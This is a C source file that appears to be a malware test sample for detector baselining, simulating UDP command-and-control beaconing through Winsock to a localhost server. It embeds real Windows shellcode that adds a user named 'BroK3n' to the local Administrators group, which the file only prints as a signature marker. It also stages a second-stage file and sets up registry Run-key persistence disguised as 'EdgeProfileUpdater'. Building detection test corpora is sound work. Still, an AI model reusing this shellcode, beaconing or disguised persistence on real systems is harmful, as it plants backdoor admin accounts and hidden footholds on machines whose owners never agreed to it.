// SAMPLE: g6_12 | UDPWinsock | Group: C2 Network & Exfiltration
// Technique: UDP Datagram Telemetry via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_12_udp_winsock.exe g6_12_udp_winsock.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_12_udp_winsock"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096
#define RECV_TIMEOUT_MS 5000

int main(void) {
    /* detector-baseline marker g6_12_udp_winsock: ClamAV shellcode signature payload */
    printf("%s\n", "\x31\xd2\xb2\x30\x64\x8b\x12\x8b\x52\x0c\x8b\x52\x1c\x8b\x42\x08\x8b\x72\x20\x8b\x12\x80\x7e\x0c\x33\x75\xf2\x89\xc7\x03\x78\x3c\x8b\x57\x78\x01\xc2\x8b\x7a\x20\x01\xc7\x31\xed\x8b\x34\xaf\x01\xc6\x45\x81\x3e\x57\x69\x6e\x45\x75\xf2\x8b\x7a\x24\x01\xc7\x66\x8b\x2c\x6f\x8b\x7a\x1c\x01\xc7\x8b\x7c\xaf\xfc\x01\xc7\x68\x4b\x33\x6e\x01\x68\x20\x42\x72\x6f\x68\x2f\x41\x44\x44\x68\x6f\x72\x73\x20\x68\x74\x72\x61\x74\x68\x69\x6e\x69\x73\x68\x20\x41\x64\x6d\x68\x72\x6f\x75\x70\x68\x63\x61\x6c\x67\x68\x74\x20\x6c\x6f\x68\x26\x20\x6e\x65\x68\x44\x44\x20\x26\x68\x6e\x20\x2f\x41\x68\x72\x6f\x4b\x33\x68\x33\x6e\x20\x42\x68\x42\x72\x6f\x4b\x68\x73\x65\x72\x20\x68\x65\x74\x20\x75\x68\x2f\x63\x20\x6e\x68\x65\x78\x65\x20\x68\x63\x6d\x64\x2e\x89\xe5\xfe\x4d\x53\x31\xc0\x50\x55\xff\xd7");

    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    /* Initialise Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_12] WSAStartup failed: %d\n", WSAGetLastError());
        return EXIT_FAILURE;
    }

    /* Create UDP socket */
    sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_12] socket() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Set receive timeout so we do not block forever if server is down */
    DWORD timeout = RECV_TIMEOUT_MS;
    if (setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO,
                   (const char *)&timeout, sizeof(timeout)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] setsockopt(SO_RCVTIMEO) failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = htons((u_short)C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_HOST);

    /* Send beacon datagram (UDP is connectionless — no connect needed) */
    int msgLen = (int)strlen(BEACON_MSG);
    if (sendto(sock, BEACON_MSG, msgLen, 0,
               (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] sendto() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Blocking recvfrom — wait for server proof datagram (up to 5 seconds) */
    struct sockaddr_in from;
    int fromLen = sizeof(from);
    memset(&from, 0, sizeof(from));

    bytesRecv = recvfrom(sock, recvBuf, sizeof(recvBuf) - 1, 0,
                         (SOCKADDR *)&from, &fromLen);
    if (bytesRecv == SOCKET_ERROR) {
        int err = WSAGetLastError();
        if (err == WSAETIMEDOUT) {
            fprintf(stderr, "[g6_12] recvfrom() timed out — server unreachable, no proof written\n");
        } else {
            fprintf(stderr, "[g6_12] recvfrom() failed: %d\n", err);
        }
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_12] Empty datagram received — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_12] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_12] UDP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;

    /* ---- Effect layer: second-stage drop, never executed (C1 v1.1) ---- */
    {
        EFFECT_APIS eff;
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_stage_file(&eff, "g6_12_udp_winsock", "g6_12_stage.bin",
                              NULL, 0, TRUE, stagedPath, sizeof(stagedPath)) != 0) {
            fprintf(stderr, "[g6_12] Effect stage failed.\n");
            ret = EXIT_FAILURE;
        }
        {
            char selfPath[MAX_PATH];
            effect_self_path(&eff, selfPath, sizeof(selfPath));
            if (effect_run_key_persistence(&eff, "g6_12_udp_winsock",
                                           "EdgeProfileUpdater", selfPath) != 0) {
                fprintf(stderr, "[g6_12] Run key persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

cleanup:
    if (sock != INVALID_SOCKET) closesocket(sock);
    WSACleanup();
    return ret;
}
